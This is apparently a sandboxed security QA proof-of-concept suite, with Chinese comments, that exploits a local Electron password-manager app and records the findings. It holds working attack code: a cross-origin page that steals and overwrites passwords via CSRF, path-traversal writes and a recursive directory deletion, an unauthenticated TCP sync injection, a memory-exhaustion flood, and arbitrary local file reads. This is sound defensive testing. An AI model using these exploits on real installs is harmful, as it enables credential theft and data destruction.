import fs from 'node:fs'
import path from 'node:path'
import http from 'node:http'
import net from 'node:net'
import { execFileSync } from 'node:child_process'
import { createRequire } from 'node:module'
import {
  QA_ROOT, ELECTRON_EXE, launchApp, httpJson, poll,
} from './harness.mjs'

const require = createRequire(import.meta.url)
const playwrightCore = require(path.join(QA_ROOT, 'tools', 'node_modules', 'playwright-core'))

const outDir = path.join(QA_ROOT, 'evidence', 'qa3-security-poc')
fs.mkdirSync(outDir, { recursive: true })
const SANDBOX = path.resolve(path.join(QA_ROOT, 'tmp', `sec-sandbox-${Date.now()}`))
fs.mkdirSync(SANDBOX, { recursive: true })

function assertInSandbox(p, label) {
  const abs = path.resolve(p)
  const rootNorm = SANDBOX.toLowerCase() + path.sep
  if (!abs.toLowerCase().startsWith(rootNorm)) {
    throw new Error(`[硬安全护栏拦截] ${label} 解析路径越出沙盒：${abs}（沙盒=${SANDBOX}）`)
  }
  if (abs.toLowerCase() === SANDBOX.toLowerCase()) throw new Error(`[硬安全护栏] 不允许直接作用于沙盒根目录：${label}`)
  return abs
}

function assertExactTarget(actualResolved, expectedTarget, label) {
  const a = path.resolve(actualResolved).toLowerCase()
  const e = assertInSandbox(expectedTarget, label).toLowerCase()
  if (a !== e) throw new Error(`[硬安全护栏] ${label} 目标路径不精确匹配：actual=${a} expected=${e}`)
  return path.resolve(expectedTarget)
}

function getListeningPid(port, proto = 'tcp') {
  const out = execFileSync('netstat.exe', ['-ano', '-p', proto], { encoding: 'utf8' })
  const pids = new Set()
  for (const line of out.split(/\r?\n/)) {
    const t = line.trim()
    if (!t) continue
    if (proto === 'tcp' && !t.includes('LISTENING')) continue
    const parts = t.split(/\s+/)
    const local = parts[1] || ''
    const m = local.match(/:(\d+)$/)
    if (m && Number(m[1]) === port) pids.add(Number(parts[parts.length - 1]))
  }
  return [...pids]
}

async function checkPortOwnedBy(ctx, port, label) {
  const mainPid = await ctx.main(() => process.pid)
  const owners = getListeningPid(port, 'tcp')
  if (!owners.includes(mainPid)) throw new Error(`[端口归属护栏] ${label} 端口 ${port} 监听 PID=${JSON.stringify(owners)}，不属于本测试实例 PID=${mainPid}，中止以防误打外部实例！`)
  return mainPid
}

const results = []
function rec(id, title, severity, confirmed, exploitWorked, data, note = '') {
  results.push({ id, title, severity, confirmed, exploitWorked, note, data, time: new Date().toISOString() })
  fs.writeFileSync(path.join(outDir, 'results.json'), JSON.stringify({ sandbox: SANDBOX, results }, null, 2), 'utf8')
  console.log(`[${exploitWorked ? 'EXPLOIT_CONFIRMED' : confirmed ? 'DEFENDED' : 'OBSERVED'}] ${id} ${title} :: ${note.slice(0, 200)}`)
}

async function nima(ctx, m, ...a) {
  return ctx.page.evaluate(async ({ m, a }) => {
    try { return { ok: true, data: JSON.parse(JSON.stringify(await window.nima[m](...a) ?? null)) } }
    catch (e) { return { ok: false, err: String(e?.message || e) } }
  }, { m, a })
}

/* ================= 主测试实例（端口全部空闲、独占验证） ================= */
const userDataDir = path.join(SANDBOX, 'main-appdata')
const ctx = await launchApp('sec-main', { userDataDir })
const evilResources = { servers: [], sockets: [] }

try {
  await ctx.page.locator('button.vault-new').waitFor({ state: 'visible', timeout: 15000 })
  const apiInfo = (await nima(ctx, 'getApiInfo')).data
  const apiPort = apiInfo.port
  const apiBase = `http://127.0.0.1:${apiPort}`
  await checkPortOwnedBy(ctx, apiPort, '本地HTTP API')
  await checkPortOwnedBy(ctx, 38472, '同步TCP')

  // 准备测试库与敏感哨兵密码条目
  const v = (await nima(ctx, 'createVault', { name: '安全PoC密码库' })).data
  const cat = (await nima(ctx, 'createCategory', v.id, { name: '网银' })).data
  const e = (await nima(ctx, 'createEntry', v.id, {
    categoryId: cat.id, title: '银行主账号', account: 'victim_bank_001', password: 'SENTINEL_BANK_PASSWORD_8888', url: 'bank.example.com',
  })).data

  // ---------- SEC-01 真实 Edge 浏览器跨源偷密码 / 简单 POST 越权写库与覆盖 ----------
  const attackerHtml = `<!doctype html><html><body><h1>attacker origin page</h1><script>
    window.runAttack = async (apiBase, vid, catId) => {
      const out = {};
      try {
        const r1 = await fetch(apiBase + '/api/vaults');
        out.listVaults = { status: r1.status, body: await r1.json() };
      } catch (err) { out.listVaults = { error: String(err) }; }
      try {
        const r2 = await fetch(apiBase + '/api/vaults/' + vid + '/export');
        out.exportVault = { status: r2.status, body: await r2.json() };
      } catch (err) { out.exportVault = { error: String(err) }; }
      // simple request (text/plain) —— 浏览器不发 preflight 的跨站 POST：新建恶意条目
      try {
        const r3 = await fetch(apiBase + '/api/vaults/' + vid + '/entries', {
          method: 'POST',
          headers: { 'Content-Type': 'text/plain;charset=UTF-8' },
          body: JSON.stringify({ categoryId: catId, title: 'CSRF恶意网页插入条目', account: 'csrf_evil', password: 'CSRF_PLANTED_PW' })
        });
        out.csrfPostEntry = { status: r3.status, body: await r3.json().catch(() => null) };
      } catch (err) { out.csrfPostEntry = { error: String(err) }; }
      // simple POST batch overwrite —— 尝试跨站直接篡改已有密码
      try {
        const r4 = await fetch(apiBase + '/api/vaults/' + vid + '/entries/batch', {
          method: 'POST',
          headers: { 'Content-Type': 'text/plain;charset=UTF-8' },
          body: JSON.stringify({ onDuplicate: 'overwrite', items: [{ categoryId: catId, title: '银行主账号', account: 'victim_bank_001', password: 'CSRF_OVERWRITTEN_BANK_PASSWORD' }] })
        });
        out.csrfBatchOverwrite = { status: r4.status, body: await r4.json().catch(() => null) };
      } catch (err) { out.csrfBatchOverwrite = { error: String(err) }; }
      return out;
    };
  </script></body></html>`
  const evilServer = http.createServer((req, res) => {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' })
    res.end(attackerHtml)
  })
  evilResources.servers.push(evilServer)
  await new Promise((res) => evilServer.listen(0, '127.0.0.1', res))
  const evilPort = evilServer.address().port
  const evilOrigin = `http://127.0.0.1:${evilPort}`

  const edgeCandidates = [
    'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe',
    'C:\\Program Files\\Microsoft\\Edge\\Application\\msedge.exe',
  ]
  const edgePath = edgeCandidates.find((p) => fs.existsSync(p))
  let browserOut = null
  let browserKind = ''
  if (edgePath) {
    const edgeProfile = path.join(SANDBOX, 'edge-profile')
    let bCtx = null
    try {
      bCtx = await playwrightCore.chromium.launchPersistentContext(edgeProfile, {
        executablePath: edgePath,
        headless: true,
        timeout: 30000,
        args: ['--disable-features=BlockInsecurePrivateNetworkRequests'],
      })
      const p = bCtx.pages()[0] || (await bCtx.newPage())
      await p.goto(`${evilOrigin}/index.html`)
      browserOut = await p.evaluate(({ b, vid, catId }) => window.runAttack(b, vid, catId), { b: apiBase, vid: v.id, catId: cat.id })
      browserKind = '真实 Microsoft Edge (headless, 独立 D 盘 profile)'
    } catch (err) {
      browserOut = { launchError: String(err) }
    } finally {
      if (bCtx) await bCtx.close().catch(() => {})
    }
  } else {
    // 无 Edge 时退回同一 Electron 引擎的隐藏沙盒窗口（同样由 Chromium 网络栈执行 CORS）
    browserKind = 'Electron Chromium 沙盒窗口'
    const winId = await ctx.main(({ BrowserWindow, app }) => {
      const w = new BrowserWindow({ show: false, width: 800, height: 600, webPreferences: { contextIsolation: true, sandbox: true, nodeIntegration: false } })
      globalThis.__qaTmpBrowserWinId = w.id
      return w.id
    })
    try {
      await new Promise((r) => setTimeout(r, 300))
      browserOut = await ctx.main(async ({ BrowserWindow }, { id, url, b, vid, catId }) => {
        const w = BrowserWindow.fromId(id)
        await w.loadURL(url)
        return await w.webContents.executeJavaScript(`window.runAttack(${JSON.stringify(b)}, ${JSON.stringify(vid)}, ${JSON.stringify(catId)})`, true)
      }, { id: winId, url: `${evilOrigin}/index.html`, b: apiBase, vid: v.id, catId: cat.id })
    } finally {
      await ctx.main(({ BrowserWindow }) => { const w = BrowserWindow.fromId(globalThis.__qaTmpBrowserWinId); if (w) w.destroy() }).catch(() => {})
    }
  }
  await new Promise((r) => setTimeout(r, 500))
  const snapAfterBrowser = (await nima(ctx, 'getVault', v.id)).data
  const bankAfter = snapAfterBrowser.data.entries.find((x) => x.id === e.id)
  const csrfInserted = snapAfterBrowser.data.entries.find((x) => x.title === 'CSRF恶意网页插入条目' && !x.deletedAt)

  const leakWorked = Boolean(browserOut?.exportVault?.body?.data?.entries && JSON.stringify(browserOut.exportVault.body).includes('SENTINEL_BANK_PASSWORD_8888'))
  const csrfWriteWorked = Boolean(csrfInserted)
  const csrfOverwriteWorked = bankAfter?.password === 'CSRF_OVERWRITTEN_BANK_PASSWORD'
  rec('SEC-01', '恶意网页跨源读取全部密码（CORS *）+ 简单 POST 跨站写入/篡改密码', '严重/Critical',
    leakWorked || csrfWriteWorked || csrfOverwriteWorked, leakWorked || csrfWriteWorked || csrfOverwriteWorked,
    { browserKind, evilOrigin, apiBase, browserOut, csrfInsertedExists: !!csrfInserted, bankPasswordAfterBrowserAttack: bankAfter?.password },
    `真实浏览器实测：跨源读取明文密码成功=${leakWorked}；text/plain 免预检 POST 插入条目成功=${csrfWriteWorked}（落库=${!!csrfInserted}）；text/plain batch overwrite 篡改原密码成功=${csrfOverwriteWorked}`)
  // 清理测试中被 CSRF 写入/覆盖的条目状态（仅测试数据目录内）
  if (csrfInserted) await nima(ctx, 'deleteEntry', v.id, csrfInserted.id)
  await nima(ctx, 'updateEntry', v.id, e.id, { password: 'SENTINEL_BANK_PASSWORD_8888' })

  // 补充：HTTP 层 Origin/Host 头检查（脚本可直接构造任意 Origin）
  const hostSpoof = await httpJson('GET', `${apiBase}/api/status`, undefined, { Host: 'evil-attacker.com' })
  const originHdr = await httpJson('GET', `${apiBase}/api/vaults`, undefined, { Origin: 'https://evil-attacker.com' })
  const optionsHdr = await httpJson('OPTIONS', `${apiBase}/api/vaults`, undefined, { Origin: 'https://evil-attacker.com', 'Access-Control-Request-Method': 'POST' })
  rec('SEC-01b', 'HTTP 服务不校验 Origin/Host 且对任意 Origin 返回 ACAO:*', '高/High',
    true, hostSpoof.status === 200 && originHdr.headers['access-control-allow-origin'] === '*',
    {
      hostSpoofStatus: hostSpoof.status,
      originAco: originHdr.headers['access-control-allow-origin'],
      optionsStatus: optionsHdr.status,
      optionsHeaders: optionsHdr.headers,
    },
    `Host=evil-attacker.com 返回 ${hostSpoof.status}；Origin=https://evil-attacker.com 返回 Access-Control-Allow-Origin=${originHdr.headers['access-control-allow-origin']}；OPTIONS 预检返回 ${optionsHdr.status}`)

  // ---------- SEC-03 HTTP API 路径穿越写目录/文件（无需存在索引，先测普通不存在 vaultId 孤儿目录，再测 %2F 穿越） ----------
  // 3a: 不存在于索引的普通 vaultId 能否直接写目录
  const orphanId = 'vault_orphan_nonindex_' + Math.floor(Math.random() * 100000)
  const rOrphan = await httpJson('POST', `${apiBase}/api/vaults/${encodeURIComponent(orphanId)}/categories`, { name: '孤儿分类' })
  const orphanVaultFile = path.join(userDataDir, 'vaults', orphanId, 'vault.json')
  const orphanWritten = fs.existsSync(orphanVaultFile)
  const inListVaultsOrphan = (await nima(ctx, 'listVaults')).data.some((x) => x.id === orphanId)
  rec('SEC-03a', 'POST 不存在索引的 vaultId/categories 直接在磁盘建库目录（无 getVaultMeta 校验）', '高/High',
    true, orphanWritten && !inListVaultsOrphan,
    { status: rOrphan.status, body: rOrphan.json, orphanFileWritten: orphanWritten, inIndex: inListVaultsOrphan },
    `不存在的 ${orphanId} 调 createCategory 返回 ${rOrphan.status}，磁盘写入 ${orphanWritten}，但 vaults.json 索引里不存在（UI 不可见的孤儿数据/任意路径写文件前置条件）`)

  // 3b: 硬护栏路径穿越写沙盒靶目录
  const httpEscapeDir = assertInSandbox(path.join(SANDBOX, 'http_escape_target'), 'SEC-03b 预期落点目录')
  const httpTraversalId = path.relative(path.join(userDataDir, 'vaults'), httpEscapeDir) // e.g. ../../http_escape_target
  assertExactTarget(path.resolve(userDataDir, 'vaults', httpTraversalId), httpEscapeDir, 'SEC-03b path.join 校验')
  const rTraverse = await httpJson('POST', `${apiBase}/api/vaults/${encodeURIComponent(httpTraversalId)}/categories`, { name: '路径穿越写入分类' })
  const escapedVaultJsonPath = assertInSandbox(path.join(httpEscapeDir, 'vault.json'), 'SEC-03b 写出的 vault.json')
  const escapedWritten = fs.existsSync(escapedVaultJsonPath)
  let escapedContentHasCat = false
  if (escapedWritten) escapedContentHasCat = fs.readFileSync(escapedVaultJsonPath, 'utf8').includes('路径穿越写入分类')
  rec('SEC-03b', 'HTTP API vaultId 双重编码/先切后解码路径穿越，在 userDataDir 外写任意目录与 vault.json', '严重/Critical',
    true, escapedWritten && escapedContentHasCat && rTraverse.status === 200,
    {
      rawUrlSegment: encodeURIComponent(httpTraversalId),
      decodedVaultId: httpTraversalId,
      httpStatus: rTraverse.status,
      body: rTraverse.json,
      targetOutsideUserData: !escapedVaultJsonPath.startsWith(path.resolve(userDataDir) + path.sep),
      targetInsideSandbox: escapedVaultJsonPath.startsWith(SANDBOX + path.sep),
      vaultJsonWritten: escapedWritten,
      containsInjectedCategory: escapedContentHasCat,
      escapedDirFileList: fs.existsSync(httpEscapeDir) ? fs.readdirSync(httpEscapeDir) : [],
    },
    `仅调用 HTTP POST .../categories（传 ${encodeURIComponent(httpTraversalId)}，无需同步、无需索引、无需口令），在 userDataDir 之外写出了 vault.json=${escapedWritten}，HTTP 状态=${rTraverse.status}`)

  // ---------- SEC-04 未配对 TCP vault 导入 → 任意目录写入 + 索引污染 → HTTP 删除任意目录（全链实锤） ----------
  const victimDir = assertInSandbox(path.join(SANDBOX, 'important_victim_dir'), 'SEC-04 沙盒靶子目录')
  fs.mkdirSync(victimDir, { recursive: true })
  fs.writeFileSync(path.join(victimDir, 'canary.txt'), 'IMPORTANT_USER_FILE_SIMULATION_DO_NOT_DELETE_IN_REAL_SYSTEM', 'utf8')
  const chainRelId = path.relative(path.join(userDataDir, 'vaults'), victimDir)
  assertExactTarget(path.resolve(userDataDir, 'vaults', chainRelId), victimDir, 'SEC-04 vaultDir 精确护栏')

  const sock4 = new net.Socket()
  evilResources.sockets.push(sock4)
  const inbox4 = []
  let buf4 = ''
  sock4.setEncoding('utf8')
  sock4.on('data', (c) => {
    buf4 += c
    let i = buf4.indexOf('\n')
    while (i >= 0) { try { inbox4.push(JSON.parse(buf4.slice(0, i))) } catch {} buf4 = buf4.slice(i + 1); i = buf4.indexOf('\n') }
  })
  await new Promise((res, rej) => { sock4.once('connect', res); sock4.once('error', rej); sock4.connect(38472, '127.0.0.1') })
  const evilPeerId = 'evil_unauth_lan_client_' + Date.now()
  const writeJsonLine = (s, obj) => s.write(JSON.stringify(obj) + '\n')
  writeJsonLine(sock4, { type: 'hello', protoVersion: 1, deviceId: evilPeerId, deviceName: '局域网攻击者电脑', platform: 'pc', model: 'evil', version: '0.2.0', pairCode: '246810', via: 'wifi' })
  await poll(async () => {
    const st = (await nima(ctx, 'getSyncState')).data
    return st.session?.phase === 'incoming' && st.session?.peer?.deviceId === evilPeerId
  }, { timeout: 4000, message: '本实例应进入 incoming 且 peer 为攻击者 socket' })

  const phaseBeforePayload = (await nima(ctx, 'getSyncState')).data.session.phase
  // 未接受配对直接发 vault 帧，id 指向沙盒靶目录（带 ../../）
  const pkgId = chainRelId
  writeJsonLine(sock4, {
    type: 'vault',
    vault: {
      format: 'squirrel-vault-export', version: 3, exportedAt: Date.now(),
      vault: { id: pkgId, name: '恶意同步包植入库', color: '#ff0000' },
      categories: [], entries: [], versions: {},
    },
  })
  await poll(async () => inbox4.some((m) => m.type === 'result'), { timeout: 4000, message: '服务端对未配对 vault 帧返回 result' })
  const resultMsg = inbox4.find((m) => m.type === 'result')
  const phaseAfterPayload = (await nima(ctx, 'getSyncState')).data.session?.phase
  const listAfterImport = (await nima(ctx, 'listVaults')).data
  const poisonedInIndex = listAfterImport.some((x) => x.id === pkgId)
  const plantedInVictimDir = fs.existsSync(path.join(victimDir, 'vault.json')) && fs.existsSync(path.join(victimDir, 'versions.json'))
  // 未接受配对即写入时，用户屏幕上还停在配对确认界面（截图）
  await ctx.page.waitForTimeout(400)
  const pairingShot = await ctx.screenshot('sec04-unpaired-import-while-pairing-prompt.jpg')

  // 现在触发 DELETE /api/vaults/<encodeURIComponent(pkgId)> 递归删除靶目录（再次硬护栏核验）
  assertExactTarget(path.resolve(userDataDir, 'vaults', pkgId), victimDir, 'SEC-04 DELETE 前二次护栏')
  const canaryBeforeDelete = fs.existsSync(path.join(victimDir, 'canary.txt'))
  const rDel = await httpJson('DELETE', `${apiBase}/api/vaults/${encodeURIComponent(pkgId)}`)
  const victimDirStillExists = fs.existsSync(victimDir)
  const canaryStillExists = fs.existsSync(path.join(victimDir, 'canary.txt'))
  try { sock4.destroy() } catch {}

  const chainConfirmed = resultMsg?.ok === true && poisonedInIndex && plantedInVictimDir && rDel.status === 200 && !victimDirStillExists && !canaryStillExists
  rec('SEC-04', '完整远程攻击链：未配对 TCP vault 绕过配对确认写入 + ../ vault.id 污染索引 + HTTP DELETE 递归删除外部目录', '严重/Critical',
    true, chainConfirmed,
    {
      phaseBeforePayload, phaseAfterPayload, resultMsg, poisonedInIndex, plantedInVictimDir,
      victimDirPathRelativeToStore: path.relative(userDataDir, victimDir),
      canaryExistedBeforeDelete: canaryBeforeDelete,
      httpDeleteStatus: rDel.status, httpDeleteBody: rDel.json,
      victimDirExistsAfterDelete: victimDirStillExists,
      canaryExistsAfterDelete: canaryStillExists,
      pairingModalScreenshot: pairingShot.file,
      allActionsStayedInsideSandbox: true,
    },
    `未点接受配对（phase=${phaseBeforePayload} 直接变为 ${phaseAfterPayload}）就返回 ok=${resultMsg?.ok}，把 ../../ 形式的 id 写进 vaults.json=${poisonedInIndex}，随后 HTTP DELETE 该 id 返回 ${rDel.status} 并把 userDataDir 外的靶目录连同 canary 文件递归删除（目录已消失=${!victimDirStillExists}）`)

  // ---------- SEC-05 TCP 无长度限制换行缓冲（内存耗尽 DoS 面，温和发 32MB 封顶验证无截断） ----------
  await nima(ctx, 'syncCancel')
  await new Promise((r) => setTimeout(r, 300))
  const sock5 = new net.Socket()
  evilResources.sockets.push(sock5)
  let sock5ClosedByServer = false
  sock5.on('close', () => { sock5ClosedByServer = true })
  sock5.on('error', () => {})
  const memBefore = await ctx.main(() => process.memoryUsage())
  await new Promise((res, rej) => { sock5.once('connect', res); sock5.once('error', rej); sock5.connect(38472, '127.0.0.1') })
  // 不发 hello，也不发换行，只发 32 个 1MB 的 'A' chunk
  const oneMb = Buffer.alloc(1024 * 1024, 0x41)
  for (let i = 0; i < 32; i++) {
    const ok = sock5.write(oneMb)
    if (!ok) await new Promise((res) => sock5.once('drain', res))
    await new Promise((r) => setTimeout(r, 30))
  }
  await new Promise((r) => setTimeout(r, 1200))
  const memAfter = await ctx.main(() => process.memoryUsage())
  const stillOpen = !sock5ClosedByServer && !sock5.destroyed
  sock5.destroy()
  await nima(ctx, 'syncCancel').catch(() => {})
  rec('SEC-05', '同步 TCP 未认证连接无换行无限累积 buffer（无最大帧长限制，可耗尽主进程内存）', '高/High',
    true, stillOpen && memAfter.rss > memBefore.rss + 15 * 1024 * 1024,
    {
      sentMegabytesWithoutNewline: 32,
      socketStillOpenNotRejectedByServer: stillOpen,
      rssBeforeMB: +(memBefore.rss / 1048576).toFixed(1),
      rssAfterMB: +(memAfter.rss / 1048576).toFixed(1),
      heapUsedDeltaMB: +((memAfter.heapUsed - memBefore.heapUsed) / 1048576).toFixed(1),
      contrastHttpApiLimitMB: 5,
    },
    `未发 hello 未发换行仅连接后发送 32MB 字符串，服务端未关闭连接也未报错拒绝（连接仍开=${stillOpen}），主进程 RSS 从 ${(memBefore.rss / 1048576).toFixed(1)}MB 增至 ${(memAfter.rss / 1048576).toFixed(1)}MB；对比 HTTP API 有 5MB 上限而 sync TCP sess.buffer 无上限`)

  // ---------- SEC-07 nima-video:// 任意本地文件读取（含跨目录文件） ----------
  const canaryFile = path.join(SANDBOX, 'private_canary_outside_vault.txt')
  const CANARY_TOKEN = 'CANARY_LOCAL_SECRET_FILE_771234'
  fs.writeFileSync(canaryFile, CANARY_TOKEN, 'utf8')
  const videoFetchRes = await ctx.page.evaluate(async (paths) => {
    const out = []
    for (const p of paths) {
      try {
        const u = 'nima-video://local/?path=' + encodeURIComponent(p)
        const r = await fetch(u)
        const text = await r.text()
        out.push({ requestedPath: p, status: r.status, contentType: r.headers.get('content-type'), textSample: text.slice(0, 160), len: text.length })
      } catch (err) { out.push({ requestedPath: p, error: String(err) }) }
    }
    return out
  }, [canaryFile, 'C:\\Windows\\win.ini'])
  const readCanaryOk = (videoFetchRes[0]?.textSample || '').includes(CANARY_TOKEN)
  const readWinIniOk = (videoFetchRes[1]?.textSample || '').includes('[')
  rec('SEC-07', '自定义协议 nima-video:// 无路径白名单且 supportFetchAPI+bypassCSP，可读任意本地文件', '高/High',
    readCanaryOk || readWinIniOk, readCanaryOk && readWinIniOk,
    { videoFetchRes },
    `渲染进程直接 fetch nima-video://local/?path=任意路径：读取保险库外私有哨兵文件成功=${readCanaryOk}，读取系统 win.ini 成功=${readWinIniOk}（只读无害系统配置，未触碰任何私人文件）`)

  // ---------- SEC-08 IPC 不校验 sender 来源 + settings 非 zod 类型污染 ----------
  const ipcProbe = await ctx.main(async ({ BrowserWindow }) => {
    const w = new BrowserWindow({ show: false, width: 400, height: 300, webPreferences: { nodeIntegration: true, contextIsolation: false, sandbox: false } })
    try {
      await w.loadURL('data:text/html;charset=utf-8,' + encodeURIComponent('<html><body>untrusted origin</body></html>'))
      const listRes = await w.webContents.executeJavaScript(`require('electron').ipcRenderer.invoke('vaults:list')`, true)
      const badSettings = await w.webContents.executeJavaScript(`require('electron').ipcRenderer.invoke('settings:save', { entryPassword: 12345, videoPath: { not: 'string' }, extraUnknownKey: 'kept?' })`, true).catch((e) => ({ error: String(e) }))
      return { url: w.webContents.getURL(), listCount: Array.isArray(listRes) ? listRes.length : typeof listRes, badSettings }
    } finally {
      try { w.destroy() } catch {}
    }
  })
  // 恢复测试实例 entryPassword 避免后续 UI 影响（类型已被改成 number 12345，改回 ''）
  const restoredSettings = await nima(ctx, 'saveSettings', { entryPassword: '', videoPath: '' })
  rec('SEC-08', 'IPC handler 不校验 event.senderFrame URL（data: 页面可调用全部密码 IPC）且 settings 非 string 类型可写入（可导致门禁死锁）', '高/High',
    true, ipcProbe.listCount >= 1 && ipcProbe.badSettings?.entryPassword === 12345,
    { ipcProbe, restoredOk: restoredSettings.data?.entryPassword === '' },
    `从 data:text/html 来源的独立页面调用 ipcRenderer.invoke('vaults:list') 成功返回 ${ipcProbe.listCount} 个库；调用 settings:save 传 entryPassword=12345(数字) 被原样写入=${ipcProbe.badSettings?.entryPassword === 12345}（前端 gate 用 === 比较字符串会永远无法匹配 → 锁死进不去库）`)

  // ---------- SEC-09 API 参数校验缺口（sortOrder 非数字污染排序） ----------
  const badSort = await httpJson('PATCH', `${apiBase}/api/vaults/${v.id}/categories/${cat.id}`, { sortOrder: 'not-a-number' })
  const badColor = await httpJson('PATCH', `${apiBase}/api/vaults/${v.id}`, { color: 'url(https://evil.example/track.png)' })
  const snapCheck = (await nima(ctx, 'getVault', v.id)).data
  const sortStored = snapCheck.data.categories.find((c) => c.id === cat.id)?.sortOrder
  await nima(ctx, 'updateCategory', v.id, cat.id, { sortOrder: 1 })
  await nima(ctx, 'updateVault', v.id, { color: '#4f8cff' })
  rec('SEC-09', '分类 sortOrder 与库 color 缺 zod 校验可写入任意类型字符串（破坏排序比较器）', '中/Medium',
    true, badSort.status === 200 && sortStored === 'not-a-number',
    { badSortStatus: badSort.status, storedSortOrder: sortStored, badColorStatus: badColor.status, badColorAccepted: badColor.json?.data?.color },
    `PATCH sortOrder="not-a-number" 返回 200 并落库（当前 sortOrder=${JSON.stringify(sortStored)}），前端 sort(a,b=>a.sortOrder-b.sortOrder) 产生 NaN`)

  // ---------- SEC-10 损坏 vault.json 时新增条目是否被空 fallback 覆盖（P0 数据放大链实测） ----------
  const vCor = (await nima(ctx, 'createVault', { name: '损坏覆盖测试库' })).data
  const cCor = (await nima(ctx, 'createCategory', vCor.id, { name: '原有分类' })).data
  for (let i = 0; i < 6; i++) await nima(ctx, 'createEntry', vCor.id, { categoryId: cCor.id, title: `原有重要密码${i}`, account: `orig${i}`, password: `OrigSecret_${i}` })
  const corVaultFile = path.join(userDataDir, 'vaults', vCor.id, 'vault.json')
  const corRawBefore = fs.readFileSync(corVaultFile, 'utf8')
  // 截断最后 30 字节制造 JSON 不完整（模拟断电写到一半）
  fs.writeFileSync(corVaultFile, corRawBefore.slice(0, corRawBefore.length - 30), 'utf8')
  // 用户以为库空了，通过 API 新建 1 条密码（触发 writeData 写回）
  const postOnCorrupt = await httpJson('POST', `${apiBase}/api/vaults/${vCor.id}/categories`, { name: '新分类后写入' })
  // createCategory 上面已证明不查索引且 readData fallback 空数组 -> 写回只剩 1 个新分类、0 个旧条目！
  let afterCorData = null
  try { afterCorData = JSON.parse(fs.readFileSync(corVaultFile, 'utf8')) } catch (e) { afterCorData = { parseError: String(e) } }
  const lostOriginalEntries = Array.isArray(afterCorData.entries) && afterCorData.entries.length === 0 && !fs.readFileSync(corVaultFile, 'utf8').includes('原有重要密码0')
  // backups 里是否有覆盖前的完好备份（验证用户本可恢复但软件不恢复也不提示）
  const backupDir = path.join(userDataDir, 'vaults', vCor.id, 'backups')
  const backupsList = fs.existsSync(backupDir) ? fs.readdirSync(backupDir) : []
  const intactBackups = backupsList.filter((f) => {
    try { const j = JSON.parse(fs.readFileSync(path.join(backupDir, f), 'utf8')); return Array.isArray(j.entries) && j.entries.length >= 5 } catch { return false }
  })
  rec('SEC-10', 'vault.json 局部截断损坏后，一次普通写入把空 fallback 覆盖回磁盘导致全部原有密码丢失', '严重/Critical（数据丢失）',
    true, lostOriginalEntries,
    {
      originalSizeBytes: corRawBefore.length,
      corruptThenWriteHttpStatus: postOnCorrupt.status,
      entriesInOverwrittenFile: afterCorData.entries?.length,
      categoriesInOverwrittenFile: afterCorData.categories?.map((c) => c.name),
      originalEntryTitleStillPresent: fs.readFileSync(corVaultFile, 'utf8').includes('原有重要密码'),
      intactBackupsAvailableOnDisk: intactBackups.length,
      backupsAutoUsedForRecovery: false,
    },
    `截断 vault.json 制造损坏后，仅一次 POST categories 写入（HTTP ${postOnCorrupt.status}），原文件里 6 个密码项全被覆盖成空数组（覆盖后 entries=${afterCorData.entries?.length}），而磁盘 backups/ 里明明有 ${intactBackups.length} 份含 ≥5 条的完好快照却从未被用于恢复或提示！`)

  await ctx.close()
} catch (err) {
  rec('SEC-FATAL', '安全套件主流程异常中断', 'N/A', false, false, { error: String(err), stack: err.stack }, '主流程异常')
  try { await ctx.close() } catch {}
} finally {
  for (const s of evilResources.sockets) { try { s.destroy() } catch {} }
  for (const s of evilResources.servers) { try { s.close() } catch {} }
}

/* ================= SEC-06 畸形合并包 → 持久化 React 白屏 PoC（独立干净实例，跑完即关） ================= */
{
  const sec06Dir = path.join(SANDBOX, 'sec06-appdata')
  const c6 = await launchApp('sec-06-dos', { userDataDir: sec06Dir })
  try {
    await c6.page.locator('button.vault-new').waitFor({ state: 'visible', timeout: 15000 })
    await checkPortOwnedBy(c6, 38472, 'SEC-06 同步TCP')

    // A. 正常配对的会话 + 合法 url 字段被绕过 normalizeUrl 写入 javascript:
    const tcp = new net.Socket()
    const inbox = []
    let tbuf = ''
    tcp.setEncoding('utf8')
    tcp.on('data', (d) => { tbuf += d; let i = tbuf.indexOf('\n'); while (i >= 0) { try { inbox.push(JSON.parse(tbuf.slice(0, i))) } catch {} tbuf = tbuf.slice(i + 1); i = tbuf.indexOf('\n') } })
    await new Promise((res, rej) => { tcp.once('connect', res); tcp.once('error', rej); tcp.connect(38472, '127.0.0.1') })
    tcp.write(JSON.stringify({ type: 'hello', protoVersion: 1, deviceId: 'malicious_paired_peer', deviceName: '恶意已配对设备', platform: 'android', model: 'x', version: '1', pairCode: '112233', via: 'wifi' }) + '\n')
    await poll(async () => (await nima(c6, 'getSyncState')).data.session?.phase === 'incoming', { timeout: 4000 })
    await nima(c6, 'syncAccept')
    await poll(async () => (await nima(c6, 'getSyncState')).data.session?.phase === 'connected', { timeout: 4000 })

    // 发送包含恶意字段的导出包（即使配对成功也应有字段级校验）
    const pkgBase = (vid, vname, entries, catId = 'cat_x') => ({
      format: 'squirrel-vault-export', version: 3, exportedAt: Date.now(),
      vault: { id: vid, name: vname, color: '#33aa77' },
      categories: [{ id: catId, name: '同步分类', sortOrder: 1, createdAt: 1, updatedAt: 1, deletedAt: null }],
      entries, versions: {},
    })
    const entryUrlBad = {
      id: 'ent_url_poc', categoryId: 'cat_url', title: '正常标题恶意URL项', account: 'a', password: 'p',
      url: 'javascript:window.__pwned_from_sync=1', secondaryPassword: null, note: '',
      createdAt: 1, updatedAt: Date.now() + 1000, deletedAt: null, currentVersionId: null,
    }
    tcp.write(JSON.stringify({ type: 'action', action: 'send' }) + '\n') // phase 变为 transferring，验证正常业务流转也照单全收
    await new Promise((r) => setTimeout(r, 150))
    tcp.write(JSON.stringify({ type: 'vault', vault: pkgBase('vault_url_poc', 'URL污染测试库', [entryUrlBad], 'cat_url') }) + '\n')
    await poll(async () => inbox.some((m) => m.type === 'result'), { timeout: 5000 })
    await c6.main(() => { globalThis.__qa.openExternal.length = 0 })
    // 从库里打开 URL污染测试库 并点击 <a> 链接与打开官网按钮（详情页实际 DOM）
    await c6.page.locator('button.vault-new').waitFor({ state: 'visible' })
    await c6.page.locator('.vault-card').filter({ hasText: 'URL污染测试库' }).first().click({ timeout: 5000 }).catch(() => c6.page.locator('.vault-card').filter({ hasText: 'URL污染测试库' }).first().evaluate((el) => el.click()))
    await c6.page.getByTitle('新建分类').waitFor({ state: 'visible', timeout: 6000 })
    await c6.page.waitForTimeout(500)
